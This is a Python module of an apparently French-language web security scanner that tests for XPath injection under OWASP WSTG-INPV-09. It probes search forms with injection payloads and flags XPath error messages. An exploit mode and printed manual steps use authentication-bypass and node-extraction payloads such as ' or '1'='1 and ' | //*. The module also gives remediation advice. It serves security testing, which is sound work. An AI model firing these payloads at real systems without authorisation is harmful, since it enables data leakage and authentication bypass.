# modules/inpv/inpv_09.py
"""
WSTG-INPV-09: Testing for XPath Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

from typing import List, Dict, Optional
import urllib.parse
import re

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_09(BaseModule):
    """
    Module de test pour les injections XPath
    Détecte les vulnérabilités dans les requêtes XML
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "XPath Injection"
        self.wstg_id = "WSTG-INPV-09"
        self.description = "Test for XPath injection vulnerabilities in XML queries"

        # Payloads XPath
        self.payloads = load_payloads('xpath_injection.txt')

        # Signatures d'erreurs XPath
        self.error_signatures = [
        'XPST0003',
        'XPST0017',
        'XPST0081',
        'FORG0001',
        'XPTY0004',
        'XPDY0002',
        'XPTH0001',
        'XPathException',
        'javax.xml.xpath',
        'XPathExpressionException',
        'Invalid XPath expression',
        'XPath evaluation failed',
        'Unbalanced parentheses',
        'Unknown node type',
        'Invalid predicate'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections XPath
        """
        self.logger.info(f" Scan XPath Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester chaque point
            for point in entry_points:
                await self._test_xpath(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Extraction de données
        """
        self.logger.info(f" Exploitation XPath sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter d'extraire des données
            data = await self._extract_data(vuln)

            if data:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 8.5
                vuln.extracted_data = data
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

        return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée (recherche XML)
        """
        entry_points = []

        # Pages de recherche courantes
        search_pages = [
        '/search', '/find', '/query', '/xmlsearch',
        '/api/search', '/products/search', '/users/find',
        '/xml/query', '/xpath', '/xmlq'
        ]

        for page in search_pages:
            url = urllib.parse.urljoin(self.target, page)

            try:
                response, status, headers = await self.http.get(url)

                if status == 200:
                    # Chercher des formulaires de recherche
                    forms = self._extract_forms(response)

                    for form in forms:
                        entry_points.append({
                        'url': form['action'],
                        'method': form['method'],
                        'fields': form['fields'],
                        'type': 'search'
                        })

            except Exception:
                continue

        return entry_points

    async def _test_xpath(self, point: Dict):
        """
        Teste un point d'entrée pour XPath injection
        """
        url = point['url']
        method = point.get('method', 'GET')
        fields = point['fields']

        for field in fields:
            field_name = field['name']

            for payload in self.payloads[:15]:
                try:
                    data = {field_name: payload}

                    if method.upper() == 'POST':
                        response, status, headers = await self.http.post(url, data=data)
                    else:
                        response, status, headers = await self.http.get(url, params=data)

                    # Vérifier les erreurs XPath
                    if self._is_xpath_error(response):
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="XPath Injection",
                        description=f"Parameter '{field_name}' is vulnerable to XPath injection",
                        severity=Severity.HIGH,
                        cvss=7.5,
                        url=url,
                        parameter=field_name,
                        method=method,
                        payload=payload,
                        evidence=self._extract_error(response),
                        solution=self._get_solution(),
                        references=[
                        "https://owasp.org/www-community/attacks/XPATH_Injection",
                        "https://portswigger.net/web-security/xpath-injection"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        break

                except Exception:
                    continue

    def _is_xpath_error(self, response: str) -> bool:
        """
        Vérifie si la réponse contient une erreur XPath
        """
        response_lower = response.lower()
        for signature in self.error_signatures:
            if signature.lower() in response_lower:
                return True
        return False

    async def _extract_data(self, vuln: Vulnerability) -> Optional[List[str]]:
        """
        Tente d'extraire des données via XPath
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        extracted = []

        # Construire des requêtes XPath pour extraire des données
        xpath_queries = [
        ("'/..", "parent"),
        ("' | //*", "all nodes"),
        ("' | //text()", "all text"),
        ("' | //@*", "all attributes"),
        ("' or '1'='1", "all records"),
        ("' and position()=1 and ''='", "first record"),
        ("count(//*)", "count nodes")
        ]

        for query, desc in xpath_queries:
            try:
                data = {param: query}
                if method.upper() == 'POST':
                    response, status, headers = await self.http.post(url, data=data)
                else:
                    response, status, headers = await self.http.get(url, params=data)

                # Si la réponse est plus grande que la normale, on a extrait des données
                if len(response) > 1000:
                    extracted.append(f"{desc}: {response[:200]}...")

            except Exception:
                continue

        return extracted if extracted else None

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _extract_error(self, response: str) -> str:
        """
        Extrait le message d'erreur XPath
        """
        for signature in self.error_signatures:
            if signature in response:
                lines = response.split('\n')
                for line in lines:
                    if signature in line:
                        return line.strip()[:200]
        return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle XPath Injection sur {vuln.parameter}",
        'steps': [
        f"1. Accédez au formulaire de recherche: {vuln.url}",
        f"2. Dans le champ {vuln.parameter}, testez: ' or '1'='1",
        "3. Si tous les résultats apparaissent, injection confirmée",
        "4. Testez aussi: ' or '1'='2",
        "5. Extraction: ' or position()=1 and ''='",
        "6. Comptage: count(//*)"
        ],
        'xpath_payloads': """
        # Contournement d'authentification
        ' or '1'='1
        ' or ''='

        # Extraction de tous les nœuds
        ' | //*
        ' | //text()
        ' | //@*

        # Extraction sélective
        ' and position()=1 and ''='
        ' and position()=2 and ''='

        # Information sur la structure
        count(//*)
        name(/*[1])
        """,
        'risk': "Extraction de données XML, contournement d'authentification",
        'impact': "Fuites d'informations, accès non autorisé"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections XPath:

        1. Validation des entrées:
        - Rejeter les caractères spéciaux: ' " [ ] ( ) =
        - Utiliser des listes blanches
        - Limiter la longueur des entrées

        2. Requêtes paramétrées:
        - Utiliser des variables dans XPath
        - Bibliothèques comme XQuery avec paramètres

        3. Échappement:
        - Échapper les apostrophes et guillemets
        - Convertir les entrées en types sécurisés

        4. Authentification robuste:
        - Ne pas exposer les erreurs XPath
        - Messages d'erreur génériques

        5. Tests:
        - Scanner régulièrement
        - Tests manuels sur les formulaires de recherche
        """
